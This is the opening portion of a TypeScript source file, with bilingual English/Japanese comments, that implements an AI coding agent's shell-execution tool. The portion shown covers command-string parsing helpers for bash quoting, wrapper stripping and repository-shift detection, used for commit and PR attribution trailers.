/**
 * @license
 * Copyright 2025 Google LLC
 * SPDX-License-Identifier: Apache-2.0
 */

// 【補足】このファイルの役割: LLM が呼び出すシェル実行ツール `run_shell_command`（ToolNames.SHELL）の本体。
// - ShellTool（宣言側。パラメータ検証とツール説明文の生成）と ShellToolInvocation（1 回の実行。
//   権限判定・確認ダイアログ・フォアグラウンド/バックグラウンド実行・出力整形）を定義する。
// - ShellTool は packages/core/src/config/config.ts のツール登録処理（new ShellTool(this)）や
//   packages/core/src/services/local-execution-environment.ts から生成される。
// - 実際のプロセス起動は ../services/shellExecutionService.ts の ShellExecutionService、
//   コマンド解析は ../utils/shell-utils.ts / ../utils/shellAstParser.ts（tree-sitter）に委譲する。
// - 付随機能: `git commit` / `gh pr create` への Co-authored-by 等の帰属情報（attribution）付与、
//   `sed -i` 編集の差分プレビュー、長時間 sleep の検出、PR とセッションの自動紐付けなど。
// - 7000 行超の大きなファイルなので、前半はコマンド文字列解析用のヘルパー関数群、
//   中盤が ShellToolInvocation、末尾がツール説明文生成と ShellTool クラスという構成。

import { measureToolOutput } from './tool-output-size.js';
import fs from 'node:fs';
import path from 'node:path';
import os from 'node:os';
import crypto from 'node:crypto';
import * as childProcess from 'node:child_process';
import { ApprovalMode, type Config } from '../config/config.js';
import { executeRuntimeShell } from '../sandbox/runtime-shell.js';
import { assertShellSandboxCwd } from '../sandbox/runtime-shell-policy.js';
import { ToolNames, ToolDisplayNames } from './tool-names.js';
import { ToolErrorType } from './tool-error.js';
import type {
  FileDiff,
  ToolInvocation,
  ToolResult,
  ToolResultDisplay,
  ToolCallConfirmationDetails,
  ToolEditConfirmationDetails,
  ToolExecuteConfirmationDetails,
  ToolConfirmationPayload,
} from './tools.js';
import type { PermissionDecision } from '../permissions/types.js';
import {
  getSessionCommitGeneration,
  registerSessionCommit,
} from '../permissions/destructive-commands.js';
import {
  BaseDeclarativeTool,
  BaseToolInvocation,
  Kind,
  ToolConfirmationOutcome,
} from './tools.js';
import { getErrorMessage, isNodeError } from '../utils/errors.js';
import { truncateToolOutput } from './truncation.js';
import { getCurrentToolCallSource } from '../code-mode/tool-call-runtime.js';
import {
  CommitAttributionService,
  type StagedFileInfo,
} from '../services/commitAttribution.js';
import { buildGitNotesCommand } from '../services/attributionTrailer.js';
import { SshExecutionEnvironment } from '../services/ssh-execution-environment.js';
import {
  commandRunsGhPrCreate,
  ghPrCreateInlineEnv,
  upsertSessionPrs,
} from '../services/session-pr-service.js';
import {
  fetchAttributionRepoKeys,
  fetchCurrentBranchName,
  fetchCurrentBranchPullRequest,
  repoKeyFromWebUrl,
  type AttributionRepoKeys,
  type BranchPullRequestSnapshot,
} from '../utils/github-prs.js';
import { findGitRoot } from '../utils/gitUtils.js';
import type {
  ShellAbortReason,
  ShellExecutionConfig,
  ShellExecutionResult,
  ShellOutputEvent,
  ShellPostPromoteHandlers,
  ShellPostPromoteSettleInfo,
  ShellRawCaptureSink,
} from '../services/shellExecutionService.js';
import {
  getShellAbortReasonKind,
  isSignalTermination,
  ShellExecutionService,
} from '../services/shellExecutionService.js';
import {
  statusFilePathFor,
  type ShellTaskRegistration,
} from '../services/backgroundShellRegistry.js';
import stripAnsi from 'strip-ansi';
import { formatMemoryUsage } from '../utils/formatters.js';
import type { AnsiOutput } from '../utils/terminalSerializer.js';
import { isSubpaths, makeRelative, shortenPath } from '../utils/paths.js';
import {
  buildOutsideWorkspaceWarning,
  buildShellExecWarnings,
  detectSelfKillCommand,
  getCommandRoot,
  getCommandRoots,
  getShellConfiguration,
  getShellDisplayName,
  hasShellSubstitution,
  SHELL_SELF_KILL_REJECTION,
  type ShellConfiguration,
  type ShellType,
  splitCommands,
  stripShellWrapper,
} from '../utils/shell-utils.js';
import { parse, type ControlOperator } from 'shell-quote';
import { createDebugLogger } from '../utils/debugLogger.js';
import { checkPriorRead, StructuredToolError } from './priorReadEnforcement.js';
import {
  isShellCommandReadOnlyASTInDirectory,
  extractCommandRules,
  parseShellCommand,
} from '../utils/shellAstParser.js';
import type Parser from 'web-tree-sitter';
import {
  applySedSubstitution,
  parseSedEditCommand,
  type SedEditInfo,
} from '../utils/sedEditParser.js';
import {
  detectLineEnding,
  ensureCrlfLineEndings,
  needsCrlfLineEndings,
  type ReadTextFileResponse,
} from '../services/fileSystemService.js';
import { createPatchSmart, getDiffStat } from './diffOptions.js';

const debugLogger = createDebugLogger('SHELL');
const DEFAULT_SHELL_OUTPUT_THRESHOLD = 30_000;
// Separator between the formatted body and each appended metadata string
// (long-run advisory, attribution warning). The reservation math and the
// append loop share it so the two cannot drift.
//
// 日本語
// 整形済みの本文と、後ろに追記する各メタデータ文字列（長時間実行の助言、帰属情報の警告）との区切り。
// 文字数の予約計算と追記ループが同じ定数を共有するので、両者がずれることはない。
const APPENDED_METADATA_SEPARATOR = '\n\n';

// 【補足】コマンド実行前の git HEAD の状態。TypeScript の判別可能なユニオン型（discriminated union）で、
// `unborn`（まだコミットが 1 つもないリポジトリ）かどうかで sha の型が変わる。
// Java の sealed interface + record に近い。コミット検出（HEAD が変わったか）に使う。
type GitHeadBeforeCommand =
  | { sha: string; unborn: false }
  | { sha: null; unborn: true };

export const SHELL_RECORD_ARTIFACT_REMINDER =
  'If this command created or rewrote a deliverable file (csv, html, sql, py, md, json, notebook, image, pdf, or an office document), call record_artifact for each one. workspacePath is relative to the current execution directory, and title is required. Do not call it for files already recorded by write_file, edit, or notebook_edit.';

/**
 * Appended when a `gh pr create` command changes directory in a way the
 * binder cannot resolve statically. Attribution then falls back to the
 * launch directory, which usually has no PR on its branch, so the create
 * would otherwise miss silently — the decline is only a debug log.
 *
 * 日本語
 * `gh pr create` コマンドが、紐付け処理（binder）で静的に解決できない形でディレクトリを
 * 移動したときに出力へ追記される注意文。その場合、帰属先は起動ディレクトリにフォールバックするが、
 * 起動ディレクトリのブランチには通常 PR が無いため、何もしなければ PR 作成の紐付けが黙って失敗する
 * （紐付けを見送ったことはデバッグログにしか出ない）。
 */
export const SHELL_PR_BINDING_DIRECTORY_NOTICE =
  'PR auto-binding fell back to the launch directory: this command\'s directory change is not statically resolvable. Set the shell tool\'s "directory" parameter to the repository you create the PR in, or register the PR on the session after creating it.';

// 【補足】出力を切り詰める（truncate）しきい値の文字数。設定で明示されていればその値、
// 無ければシェル専用の既定値 30,000 文字を使う。
function getShellOutputThreshold(config: Config): number {
  return config.isTruncateToolOutputThresholdExplicit()
    ? config.getTruncateToolOutputThreshold()
    : DEFAULT_SHELL_OUTPUT_THRESHOLD;
}

/**
 * Model-facing liveness guidance shared verbatim by both background
 * launch paths (`executeBackground` and the foreground→background
 * promote), so the two copies cannot drift (#7626).
 *
 * 日本語
 * モデル向けの「プロセスが生きているかの確認方法」の案内文。2 つのバックグラウンド起動経路
 * （`executeBackground` と、フォアグラウンド→バックグラウンドへの昇格（promote））で同じ文面を
 * 共有するので、2 つのコピーがずれることはない（#7626）。
 * 【補足】出力ファイルが空でも、TTY でない stdout はブロックバッファリングされるため
 * 生存判定に使えない、という注意をモデルに伝えている。
 */
function statusFileGuidance(outputPath: string): string {
  return (
    `status file: ${statusFilePathFor(outputPath)}\n` +
    `To check whether this process is still running, Read the status file (status: running|completed|failed|cancelled). ` +
    `Do NOT infer liveness from the output file: programs often block-buffer stdout when not attached to a TTY, so an empty output file is normal while the process is alive (for live output, re-run with e.g. \`python -u\` or \`stdbuf -oL\`).`
  );
}

/**
 * Strip a single bare trailing `&` (bash background operator) from a
 * command string. Returns the input unchanged if the trailing form is
 * `&&` (logical AND), `\&` (escaped literal `&`), or there is no `&`
 * at the end at all. Linear time, no regex backtracking risk.
 *
 * 日本語
 * コマンド文字列の末尾にある単独の `&`（bash のバックグラウンド演算子）を 1 つだけ取り除く。
 * 末尾が `&&`（論理 AND）、`\&`（エスケープされたリテラルの `&`）、または末尾に `&` が無い場合は
 * 入力をそのまま返す。線形時間で、正規表現のバックトラッキングの危険もない。
 * 【補足】is_background 指定時に自前でバックグラウンド化するため、モデルが付けた `&` を外す用途。
 */
function stripTrailingBackgroundAmp(command: string): string {
  const trimmed = command.trimEnd();
  if (!trimmed.endsWith('&')) return command;
  if (trimmed.endsWith('&&')) return command;
  if (trimmed.endsWith('\\&')) return command;
  return trimmed.slice(0, -1).trimEnd();
}

/**
 * Escape `s` so it is safe to interpolate inside a bash double-quoted
 * string. Inside `"..."`, bash still interprets `$`, backtick, `\`, and
 * `"`; escape those four. Newlines and other characters are literal.
 *
 * 日本語
 * `s` を bash のダブルクォート文字列内へ安全に埋め込めるようエスケープする。`"..."` の中でも
 * bash は `$`、バッククォート、`\`、`"` の 4 つを解釈するので、それらをエスケープする。
 * 改行などその他の文字はそのまま（リテラル）扱い。
 */
function escapeForBashDoubleQuote(s: string): string {
  return s.replace(/[\\"$`]/g, '\\$&');
}

/**
 * Escape `s` so it is safe to interpolate inside a bash single-quoted
 * string. Bash single quotes have no escape mechanism — the standard
 * trick is to close the quote, emit a backslash-escaped `'`, and reopen.
 *
 * 日本語
 * `s` を bash のシングルクォート文字列内へ安全に埋め込めるようエスケープする。シングルクォート内には
 * エスケープ機構が無いため、定番の手法として「クォートを閉じる → `\'` を出す → クォートを開き直す」
 * （`'` → `'\''`）を使う。
 */
function escapeForBashSingleQuote(s: string): string {
  return s.replace(/'/g, "'\\''");
}

/**
 * Return the LAST match from a RegExp.matchAll iterator, or `null` if
 * the iterator is empty. Used to find the final `-m` / `--body` flag
 * in a command segment: git/gh both honour the LAST occurrence when
 * multiple are passed, so the trailer has to land in that match to be
 * picked up by the actual commit / PR body.
 *
 * 日本語
 * RegExp.matchAll のイテレータから「最後の」マッチを返す。空なら `null`。コマンドの一区間（segment）内で
 * 最後の `-m` / `--body` フラグを探すのに使う。git も gh も複数指定されたら最後の指定を採用するため、
 * 実際のコミットメッセージ/PR 本文に反映させるには、トレーラーをそのマッチに入れる必要がある。
 */
function lastMatchOf<T extends RegExpMatchArray>(
  matches: IterableIterator<T>,
): T | null {
  let result: T | null = null;
  for (const m of matches) result = m;
  return result;
}

/**
 * Return the position of the first unquoted `#` (start-of-comment) in
 * `s`, or -1 if none. Bash treats `#` as a comment marker only when it
 * begins a word — at start of input or preceded by whitespace — and
 * not when it appears inside a single- or double-quoted region. This
 * mirrors that semantics so the `-m` / `--body` rewriters can scope
 * their regex to the pre-comment part of a segment and avoid splicing
 * the trailer into a comment-out flag like
 * `git commit -m "real" # -m "fake"`, where the actual commit gets
 * "real" but `lastMatchOf` would otherwise pick the comment's `-m
 * "fake"` and put the trailer there.
 *
 * 日本語
 * `s` 内で最初の「クォートされていない `#`」（コメント開始）の位置を返す。無ければ -1。
 * bash が `#` をコメント記号とみなすのは、単語の先頭（入力の先頭または空白の直後）にあり、かつ
 * シングル/ダブルクォートの内側でない場合だけ。この関数はその意味論を再現する。これにより
 * `-m` / `--body` の書き換え処理は正規表現の適用範囲をコメントより前に限定でき、
 * `git commit -m "real" # -m "fake"` のようなコメントアウトされたフラグにトレーラーを
 * 差し込む事故を防げる（実際のコミットは "real" を受け取るが、`lastMatchOf` だけだと
 * コメント側の `-m "fake"` を選んでしまう）。
 */
function findUnquotedCommentStart(s: string): number {
  let inSingle = false;
  let inDouble = false;
  let i = 0;
  while (i < s.length) {
    const c = s[i]!;
    if (c === '\\' && !inSingle && i + 1 < s.length) {
      i += 2;
      continue;
    }
    if (c === "'" && !inDouble) {
      inSingle = !inSingle;
      i++;
      continue;
    }
    if (c === '"' && !inSingle) {
      inDouble = !inDouble;
      i++;
      continue;
    }
    if (c === '#' && !inSingle && !inDouble) {
      const prev = i === 0 ? '' : s[i - 1]!;
      if (prev === '' || /\s/.test(prev)) return i;
    }
    i++;
  }
  return -1;
}

/**
 * Helpers for the nested-match-rejection logic shared between
 * addCoAuthorToGitCommit and addAttributionToPR. Both functions pick
 * the LAST `-m` / `--body` occurrence across two quote styles, but
 * have to reject a candidate that's nested INSIDE the other's range
 * — e.g. `git commit -m "docs mention -m 'flag'"` where the inner
 * `-m 'flag'` lives entirely inside the outer `-m "..."`. Without
 * the nesting check the inner (later) match would win and the
 * trailer would land in the body text.
 *
 * Extracted to module scope so future bug fixes can't apply to only
 * one of the two call sites.
 *
 * 日本語
 * addCoAuthorToGitCommit と addAttributionToPR が共有する「入れ子マッチの除外」ロジック用ヘルパー。
 * どちらも 2 種類のクォート形式をまたいで最後の `-m` / `--body` を選ぶが、片方の範囲の「内側」に
 * 入れ子になった候補は除外しなければならない。例: `git commit -m "docs mention -m 'flag'"` では、
 * 内側の `-m 'flag'` が外側の `-m "..."` の中に丸ごと含まれる。入れ子判定が無いと内側（後ろ側）の
 * マッチが勝ち、トレーラーが本文テキストの途中に入ってしまう。
 *
 * 将来のバグ修正が片方の呼び出し箇所だけに適用されることのないよう、モジュールスコープに切り出した。
 * 【補足】matchSpan はマッチの [開始, 終了) 範囲を返し、isMatchInside は inner が outer に包含されるかを判定する。
 */
function matchSpan(
  m: RegExpMatchArray | null,
): { start: number; end: number } | null {
  return m ? { start: m.index ?? 0, end: (m.index ?? 0) + m[0].length } : null;
}

function isMatchInside(
  inner: RegExpMatchArray | null,
  outer: RegExpMatchArray | null,
): boolean {
  const i = matchSpan(inner);
  const o = matchSpan(outer);
  return !!(i && o && i.start >= o.start && i.end <= o.end);
}

/**
 * Pick the LAST non-nested match across two quote styles. Mirrors the
 * algorithm both rewriters use: prefer whichever appears later in the
 * segment, but if either match lives inside the other's range, take
 * the OUTER one. Returns the chosen match plus a marker telling the
 * caller which style won (so they can pick the right escape function).
 *
 * 日本語
 * 2 種類のクォート形式のマッチから、入れ子でない「最後の」マッチを選ぶ。両方の書き換え処理と同じ
 * アルゴリズムで、セグメント内でより後ろに現れる方を優先するが、どちらかが相手の範囲内にある場合は
 * 外側の方を採用する。選んだマッチと、どちらの形式が勝ったか（呼び出し側が適切なエスケープ関数を
 * 選べるように）を返す。
 */
function pickOuterLastMatch<T extends RegExpMatchArray | null>(
  doubleMatch: T,
  singleMatch: T,
): { match: T; isDouble: boolean } {
  if (doubleMatch && singleMatch) {
    if (isMatchInside(singleMatch, doubleMatch)) {
      return { match: doubleMatch, isDouble: true };
    }
    if (isMatchInside(doubleMatch, singleMatch)) {
      return { match: singleMatch, isDouble: false };
    }
    return (doubleMatch.index ?? 0) > (singleMatch.index ?? 0)
      ? { match: doubleMatch, isDouble: true }
      : { match: singleMatch, isDouble: false };
  }
  if (doubleMatch) return { match: doubleMatch, isDouble: true };
  return { match: singleMatch, isDouble: false };
}

/**
 * Tokenise a single shell-command segment via `shell-quote`. Returns
 * the parsed string tokens with leading env-var assignments and a
 * small allowlist of safe wrappers (`sudo`, `command`, with their
 * flag block consumed) stripped. Returns `null` if the segment
 * doesn't parse — the caller should then skip the segment.
 *
 * Using `shell-quote.parse` (rather than a regex scan) is what makes
 * quoted env values (`FOO="a b" cmd`) tokenise correctly and avoids
 * the polynomial regex behaviour CodeQL flagged on the previous
 * `\S*\s+`-based slicing loop.
 *
 * 日本語
 * シェルコマンドの 1 セグメントを `shell-quote` でトークン化する。先頭の環境変数代入と、
 * 安全なラッパーの小さな許可リスト（`sudo`、`command`。それらのフラグ部分も消費する）を
 * 取り除いた文字列トークンを返す。パースできなければ `null` を返すので、呼び出し側はその
 * セグメントをスキップすること。
 *
 * 正規表現スキャンではなく `shell-quote.parse` を使うことで、クォートされた環境変数値
 * （`FOO="a b" cmd`）を正しくトークン化でき、以前の `\S*\s+` ベースの切り出しループで CodeQL が
 * 指摘した多項式時間の正規表現挙動（ReDoS の一種）も避けられる。
 * 【補足】戻り値 `null` は「別リポジトリを指す可能性があるので帰属付与の対象外」という意味でも使われる。
 */
function tokeniseSegment(segment: string): string[] | null {
  let tokens: string[];
  try {
    // Pass an env getter that preserves `$NAME` references in tokens
    // rather than collapsing them to `''` (shell-quote's default).
    // Without this, `cd $HOME` parses as `['cd', '']` and the downstream
    // `target.includes('$')` repo-shift detection silently fails: an
    // env-var that points to another repo would get treated as a
    // same-repo no-op and our Co-authored-by trailer would land on a
    // commit in whatever repo `$HOME`/`$REPO_ROOT` resolves to at
    // runtime. Same problem in `parseGitInvocation` for `git -C $HOME`.
    // Single-quoted forms (`cd '$HOME'`) end up looking like a variable
    // reference too, but in practice nobody creates a directory named
    // literally `$HOME`, so over-flagging is the conservative-correct
    // choice.
    //
    // 日本語
    // `$NAME` 参照を `''` に潰す（shell-quote の既定動作）のではなく、トークン内にそのまま残す
    // env ゲッターを渡す。これが無いと `cd $HOME` が `['cd', '']` とパースされ、後段の
    // `target.includes('$')` によるリポジトリ移動検出が黙って失敗する。別リポジトリを指す環境変数が
    // 同一リポジトリ内の no-op 扱いになり、Co-authored-by トレーラーが実行時に `$HOME`/`$REPO_ROOT` が
    // 指すリポジトリのコミットに付いてしまう。`git -C $HOME` に対する `parseGitInvocation` でも同じ問題が起きる。
    // シングルクォート形式（`cd '$HOME'`）も変数参照に見えてしまうが、実際に `$HOME` という名前の
    // ディレクトリを作る人はいないので、過剰に検出する方が保守的で正しい選択である。
    tokens = parse(segment, (key) => '$' + key).filter(
      (t): t is string => typeof t === 'string',
    );
  } catch (e) {
    debugLogger.warn(
      `tokeniseSegment: parse failed for "${segment.slice(0, 80)}": ${
        e instanceof Error ? e.message : String(e)
      }`,
    );
    return null;
  }
  let i = 0;
  // Skip env-var assignments (KEY=value). If the key is one of the
  // git-repo-redirecting variables, refuse to tokenise the segment at
  // all: `GIT_DIR=elsewhere/.git git commit ...` runs against another
  // repository, so treating it as an in-cwd commit and stamping our
  // attribution onto it would be wrong (and a `Co-authored-by` trailer
  // would land on a commit in a repo the user didn't expect us to touch).
  //
  // 日本語
  // 環境変数代入（KEY=value）を読み飛ばす。キーが git のリポジトリ参照先を変える変数のいずれかなら、
  // セグメントのトークン化自体を拒否する。`GIT_DIR=elsewhere/.git git commit ...` は別リポジトリに対して
  // 実行されるため、cwd 内のコミットとして扱い帰属情報を付けるのは誤り（ユーザーが想定していない
  // リポジトリのコミットに `Co-authored-by` トレーラーが付いてしまう）。
  while (i < tokens.length) {
    const key = leadingEnvAssignmentKey(tokens[i]!);
    if (key === null) break;
    if (GIT_ENV_SHIFTS_REPO.has(key)) return null;
    i++;
  }
  // Strip a single safe wrapper, then any leading flag tokens it
  // took. Sudo's value-taking flags (`-u user`, `-g group`,
  // `-h host`, `-D path`, `-r role`, `-t type`) consume the next
  // argv slot, so without explicitly knowing which take values we'd
  // leave e.g. `user` standing in for the program in
  // `sudo -u user git commit ...`. `command` doesn't take any flag
  // values. `env` accepts both flags (`-i`, `-S`, `-u name`) AND
  // `KEY=VALUE` argv entries before the program — both need
  // skipping so `env GIT_COMMITTER_DATE=now git commit ...` resolves
  // to `git`.
  //
  // 日本語
  // 安全なラッパーを 1 つだけ取り除き、続いてそれが受け取った先頭のフラグトークン群も取り除く。
  // sudo の値を取るフラグ（`-u user`、`-g group`、`-h host`、`-D path`、`-r role`、`-t type`）は
  // 次の argv 要素を消費するため、どれが値を取るかを明示的に知らないと、
  // `sudo -u user git commit ...` で `user` がプログラム名として残ってしまう。`command` は値を取る
  // フラグを持たない。`env` はフラグ（`-i`、`-S`、`-u name`）に加えて、プログラムの前に `KEY=VALUE` 形式の
  // argv も受け付けるので、両方を読み飛ばして `env GIT_COMMITTER_DATE=now git commit ...` を
  // `git` に解決できるようにする。
  if (tokens[i] === 'sudo' || tokens[i] === 'command' || tokens[i] === 'env') {
    const wrapper = tokens[i];
    i++;
    while (i < tokens.length && tokens[i]!.startsWith('-')) {
      const flag = tokens[i]!;
      i++;
      // `env -C DIR` / `env --chdir DIR` (GNU coreutils 8.30+) and
      // `sudo -D DIR` / `sudo --chdir DIR` (Linux sudo with --chdir)
      // both relocate the working directory before exec. Treat the
      // segment as repo-shifting (same contract as a leading
      // `GIT_DIR=...` assignment) so we don't stamp our trailer onto
      // a commit that landed in a different repository.
      //
      // Also catch the attached-value forms `--chdir=DIR` and the
      // short-form `-CDIR` / `-DDIR` that shell-quote tokenises as a
      // single argv entry. Without this, `sudo --chdir=/tmp git
      // commit` and `env -C/tmp git commit` would both pass through
      // the bare-flag check (which is set-membership, not prefix-
      // match) and silently land our trailer on a commit in the
      // wrong repo.
      //
      // 日本語
      // `env -C DIR` / `env --chdir DIR`（GNU coreutils 8.30 以降）と `sudo -D DIR` / `sudo --chdir DIR`
      // （--chdir 対応の Linux sudo）は、どちらも exec 前に作業ディレクトリを移動する。先頭の
      // `GIT_DIR=...` 代入と同じ扱いでセグメントを「リポジトリ移動あり」とみなし、別リポジトリに
      // 作られたコミットへトレーラーを付けないようにする。
      //
      // 値を連結した形（`--chdir=DIR`）や、shell-quote が 1 つの argv にまとめる短縮形
      // （`-CDIR` / `-DDIR`）も検出する。これが無いと `sudo --chdir=/tmp git commit` や
      // `env -C/tmp git commit` は、素のフラグ判定（前方一致ではなく集合への所属判定）をすり抜け、
      // 誤ったリポジトリのコミットに黙ってトレーラーが付いてしまう。
      const shiftSet =
        wrapper === 'env'
          ? ENV_FLAGS_SHIFT_CWD
          : wrapper === 'sudo'
            ? SUDO_FLAGS_SHIFT_CWD
            : null;
      if (shiftSet && isShiftCwdFlag(flag, shiftSet)) {
        return null;
      }
      // Value-taking flag tables, per wrapper: `sudo -u user`,
      // `env -u NAME` (unset), `env -S string` (split-string args).
      // `command` has no value-taking options in this allowlist.
      // Without skipping the value, `env -u FOO git commit ...`
      // would leave `FOO` as `tokens[0]` and the parser would treat
      // it as the program — masking the real `git commit`.
      //
      // 日本語
      // ラッパーごとの「値を取るフラグ」表: `sudo -u user`、`env -u NAME`（変数の削除）、
      // `env -S string`（文字列を引数に分割）。この許可リストでは `command` は値を取るオプションを持たない。
      // 値を読み飛ばさないと、`env -u FOO git commit ...` で `FOO` が `tokens[0]` に残り、
      // パーサーがそれをプログラム名とみなして本当の `git commit` を見落とす。
      const takesValue =
        (wrapper === 'sudo' && SUDO_FLAGS_WITH_VALUE.has(flag)) ||
        (wrapper === 'env' && ENV_FLAGS_WITH_VALUE.has(flag));
      if (takesValue && i < tokens.length) {
        i++;
      }
    }
    // `env` puts KEY=VALUE pairs between its flags and the real
    // program, so skip those too. Same git-repo-redirect bail as
    // above applies — a `env GIT_DIR=elsewhere git commit` segment
    // is non-attributable.
    //
    // 日本語
    // `env` はフラグと本当のプログラムとの間に KEY=VALUE の組を置けるので、それらも読み飛ばす。
    // 上と同じく git のリポジトリ参照先を変える変数なら打ち切る（`env GIT_DIR=elsewhere git commit` の
    // セグメントは帰属付与の対象外）。
    if (wrapper === 'env') {
      while (i < tokens.length) {
        const key = leadingEnvAssignmentKey(tokens[i]!);
        if (key === null) break;
        if (GIT_ENV_SHIFTS_REPO.has(key)) return null;
        i++;
      }
    }
  }
  return tokens.slice(i);
}

// 【補足】終了コード 1 を「エラー」ではなく「該当なし/差分あり/偽」という正常な結果として返すコマンド群。
// 例: grep はマッチ無しで 1、diff は差分ありで 1、test/[ は偽で 1 を返す。
// isShellExitError() で、これらの exit 1 をツール失敗扱いしないために使う。
const EXIT_ONE_IS_NOT_ERROR_COMMANDS = new Set([
  'grep',
  'rg',
  'diff',
  'test',
  '[',
  '[[',
]);

const PIPELINE_ALLOWED_OPERATORS = new Set<ControlOperator['op']>([
  '|',
  '|&',
  '<<<',
  '>>',
  '>&',
  '<&',
  '<',
  '>',
]);

// 【補足】コマンド全体の終了ステータスを決めるセグメント（コマンド片）を返す。
// 1 セグメントならそれ自身。複数ならパイプライン（`|` / `|&` とリダイレクトのみで構成）の場合に限り、
// 終了ステータスを決める最後のセグメントを返す。`&&` や `;` を含むなど判断できない場合は null。
// shell-quote の parse 結果から ControlOperator（演算子オブジェクト）だけを型ガードで抽出している。
function getExitStatusSegment(command: string): string | null {
  const segments = splitCommands(command);
  if (segments.length === 1) return segments[0]!;

  try {
    const operators = parse(command, (key) => '$' + key).filter(
      (token): token is ControlOperator =>
        typeof token === 'object' && token !== null && 'op' in token,
    );
    if (
      !operators.some(({ op }) => op === '|' || op === '|&') ||
      operators.some(({ op }) => !PIPELINE_ALLOWED_OPERATORS.has(op))
    ) {
      return null;
    }
  } catch {
    return null;
  }

  return segments.at(-1) ?? null;
}

// 【補足】終了コードがツールとしての「エラー」にあたるかを判定する。
// 0/null は成功、2 以上は常にエラー。1 の場合は、終了ステータスを決めるコマンドが
// grep/diff/test などなら正常扱い（false）、それ以外はエラー（true）。
// 実行ファイル名は Windows パス・拡張子（.exe/.cmd/.bat）も考慮して basename 化して比較する。
function isShellExitError(command: string, exitCode: number | null) {
  if (exitCode === null || exitCode === 0) return false;
  if (exitCode >= 2) return true;

  const exitStatusSegment = getExitStatusSegment(command);
  if (!exitStatusSegment) return true;

  const tokens = tokeniseSegment(exitStatusSegment);
  const executable = tokens?.[0];
  if (!executable) return true;

  const commandName = path
    .basename(path.win32.basename(executable))
    .replace(/\.(?:exe|cmd|bat)$/i, '');
  return !EXIT_ONE_IS_NOT_ERROR_COMMANDS.has(commandName);
}

// 【補足】sudo の「次の argv を値として消費する」フラグ一覧。tokeniseSegment() で
// `sudo -u user git commit` の `user` をプログラム名と誤認しないために読み飛ばす対象。
const SUDO_FLAGS_WITH_VALUE = new Set([
  '-u',
  '-g',
  '-h',
  '-D',
  '-r',
  '-t',
  '-C',
  '--user',
  '--group',
  '--host',
  '--chdir',
  '--role',
  '--type',
]);

// `env`'s value-taking flags. `-u NAME` unsets a variable;
// `-S "string"` splits a single string into args. Without skipping
// the value, `env -u FOO git commit ...` would leave `FOO` as the
// next token and the parser would treat it as the program.
//
// 日本語
// `env` の値を取るフラグ。`-u NAME` は変数を削除し、`-S "string"` は 1 つの文字列を引数に分割する。
// 値を読み飛ばさないと、`env -u FOO git commit ...` で `FOO` が次のトークンとして残り、
// パーサーがそれをプログラム名とみなしてしまう。
const ENV_FLAGS_WITH_VALUE = new Set(['-u', '--unset', '-S', '--split-string']);

// `env`'s flags that relocate the working directory (and therefore
// the implicit repository) before exec — GNU coreutils 8.30+'s
// `-C DIR` / `--chdir DIR`. A `git commit` inside such an env wrapper
// runs against whatever repo lives at DIR, NOT our cwd, so we must
// refuse the segment outright the same way `cd /elsewhere && git
// commit` is refused. Returning null from tokeniseSegment makes the
// segment non-attributable, which suppresses both trailer injection
// and the per-file note.
//
// 日本語
// exec 前に作業ディレクトリ（つまり暗黙のリポジトリ）を移動させる `env` のフラグ。
// GNU coreutils 8.30 以降の `-C DIR` / `--chdir DIR`。このラッパー内の `git commit` は cwd ではなく
// DIR にあるリポジトリに対して実行されるので、`cd /elsewhere && git commit` と同様にセグメントを
// 丸ごと拒否する必要がある。tokeniseSegment が null を返すとセグメントは帰属付与の対象外になり、
// トレーラーの注入とファイル単位の note（git notes）の両方が抑止される。
const ENV_FLAGS_SHIFT_CWD = new Set(['-C', '--chdir']);

// `sudo`'s flags that relocate the working directory before exec.
// Linux sudo's `-D DIR` / `--chdir DIR` (1.9.2+) makes the inner
// command run in DIR, which means a `git commit` underneath it
// targets DIR's repo, not ours. Refuse the segment.
//
// 日本語
// exec 前に作業ディレクトリを移動させる `sudo` のフラグ。Linux sudo の `-D DIR` / `--chdir DIR`
// （1.9.2 以降）は内側のコマンドを DIR で実行させるため、その下の `git commit` は我々ではなく
// DIR のリポジトリを対象にする。そのセグメントは拒否する。
const SUDO_FLAGS_SHIFT_CWD = new Set(['-D', '--chdir']);

/**
 * Match a flag token against a SHIFT_CWD set, including attached-value
 * forms. Bare `--chdir`/`-D`/`-C` are caught by direct set membership;
 * the long attached form `--name=value` matches when `--name` is in the
 * set, and the short attached form `-Xvalue` matches when `-X` is in
 * the set AND the token is longer than the flag (so `-D` alone doesn't
 * spuriously match `-D` against itself twice).
 *
 * 日本語
 * フラグトークンが SHIFT_CWD 集合に該当するかを、値を連結した形も含めて判定する。素の
 * `--chdir`/`-D`/`-C` は集合への所属で直接検出する。長い連結形 `--name=value` は `--name` が集合にあれば
 * 一致、短い連結形 `-Xvalue` は `-X` が集合にあり、かつトークンがフラグより長い場合に一致する
 * （`-D` 単体が自分自身と二重にマッチしないように）。
 */
function isShiftCwdFlag(flag: string, set: ReadonlySet<string>): boolean {
  if (set.has(flag)) return true;
  for (const f of set) {
    if (f.startsWith('--') && flag.startsWith(f + '=')) return true;
    if (
      f.length === 2 &&
      f.startsWith('-') &&
      flag.startsWith(f) &&
      flag.length > 2
    ) {
      return true;
    }
  }
  return false;
}

/**
 * Environment variables that redirect git's repository selection. A
 * leading `GIT_DIR=...`, `GIT_WORK_TREE=...`, etc. on a command makes
 * the inner `git commit` operate on a different repo than our cwd
 * suggests; treating it as an in-cwd commit would attach our
 * `Co-authored-by` trailer (and per-file note) to the wrong
 * repository. tokeniseSegment refuses to parse such segments so the
 * caller skips them.
 *
 * Identity / date variables (`GIT_AUTHOR_*`, `GIT_COMMITTER_*`) are
 * deliberately NOT in this set — they tweak the commit's metadata
 * but don't move it to another repo, so attribution is still
 * meaningful.
 *
 * 日本語
 * git のリポジトリ選択を切り替える環境変数。コマンド先頭に `GIT_DIR=...`、`GIT_WORK_TREE=...` などが
 * あると、内側の `git commit` は cwd から想像されるのとは別のリポジトリで動く。それを cwd 内の
 * コミットとして扱うと、`Co-authored-by` トレーラー（とファイル単位の note）を誤ったリポジトリに
 * 付けてしまう。tokeniseSegment はそのようなセグメントのパースを拒否し、呼び出し側はスキップする。
 *
 * 作者/日付系の変数（`GIT_AUTHOR_*`、`GIT_COMMITTER_*`）は意図的にこの集合に含めない。
 * コミットのメタデータを変えるだけで別リポジトリへは移さないので、帰属付与は依然として意味がある。
 */
// `GIT_NAMESPACE` is intentionally NOT here: it prefixes ref names
// within the same repository, but the working tree and object store
// are unchanged, so a `git commit` under it still lands in our cwd's
// repo. The set covers ONLY variables that change which on-disk
